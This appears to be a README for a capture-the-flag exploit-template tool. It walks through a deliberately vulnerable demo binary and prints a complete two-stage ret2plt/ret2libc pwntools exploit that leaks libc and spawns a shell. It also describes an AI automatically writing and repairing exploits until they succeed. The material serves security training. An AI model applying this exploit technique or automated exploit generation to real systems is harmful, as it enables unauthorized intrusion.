# Examples

- **`demo`** (this page) — a from-scratch ret2plt→ret2libc challenge.
- **[`ret2csu/`](ret2csu/)** — the same binary solved two ways (hand-assembled
  CSU vs. our `Ret2Csu()` one-liner), both popping a shell.

---

# Example: `demo` — ret2plt leak → ret2libc

A minimal, reproducible challenge to see `pwntemplate` end to end.

`demo` is **No-PIE, NX on, no canary**, has a `read()` stack overflow, and does
**not** contain `system`/`"/bin/sh"` — so the intended solution is: leak libc via
`puts(puts@got)`, then call `system("/bin/sh")` from libc. A small gadget stash
guarantees `pop rdi` / `pop rsi;r15` exist.

## 0. Build it

```bash
cd examples
make            # produces ./demo   (needs gcc)
```

## 1. Analyze + generate a template

```bash
pwntemplate ./demo
```

You'll get `pwn_challenge_demo/` with the analysis artifacts and `xploit.py`.
The technique checklist confirms the intended path:

```
ret2libc      ✔ YES   needs libc leak via puts() then system from libc
ret2plt leak  ✔ YES   leak puts(got) → libc base
one_gadget    ✔ YES   4 candidate(s): 0xe1e6f, ...  (constraints in one_gadget.txt)
```

Key facts it recovers automatically:

```
POP_RDI = 0x401146
puts@plt / puts@got, read@plt, elf.sym.main
libc.so.6 copied into the workdir
```

## 2a. Let the AI write & self-repair the exploit

```bash
export ANTHROPIC_API_KEY=sk-ant-...      # or a relay via ANTHROPIC_BASE_URL
pwntemplate ./demo --repair
```

This writes `pwn_challenge_demo/xploit_ai.py`, runs it, and fixes it until it
pops a shell. Then:

```bash
cd pwn_challenge_demo
python3 xploit_ai.py            # local shell
python3 xploit_ai.py REMOTE     # after editing HOST/PORT
```

## 2b. Or write it yourself using the generated constants

The intended exploit, using the values `pwntemplate` put in `xploit.py`:

```python
from pwn import *

elf  = context.binary = ELF('./demo')
libc = ELF('./libc.so.6')

POP_RDI = 0x401146
RET     = 0x401016            # from the template's gadget list (stack alignment)
OFFSET  = 72                  # 64-byte buf + saved rbp (or use find_cycle())

io = process('./demo')        # or remote(HOST, PORT)
io.recvuntil(b'Overflow me:\n')

# stage 1: leak puts@libc, return to main
r  = b'A'*OFFSET
r += p64(POP_RDI) + p64(elf.got['puts'])
r += p64(elf.plt['puts'])
r += p64(elf.sym['main'])
io.send(r)

leak = u64(io.recvline().strip().ljust(8, b'\x00'))
libc.address = leak - libc.sym['puts']
log.success(f'libc base = {hex(libc.address)}')

# stage 2: system("/bin/sh")
r  = b'A'*OFFSET
r += p64(RET) + p64(POP_RDI) + p64(next(libc.search(b'/bin/sh\x00')))
r += p64(libc.sym['system'])
io.send(r)
io.interactive()
```

## 3. Clean up

```bash
make clean       # removes ./demo and pwn_challenge_demo/
```

> Note: `pwn_challenge_*/` is git-ignored, so generated output won't be committed.
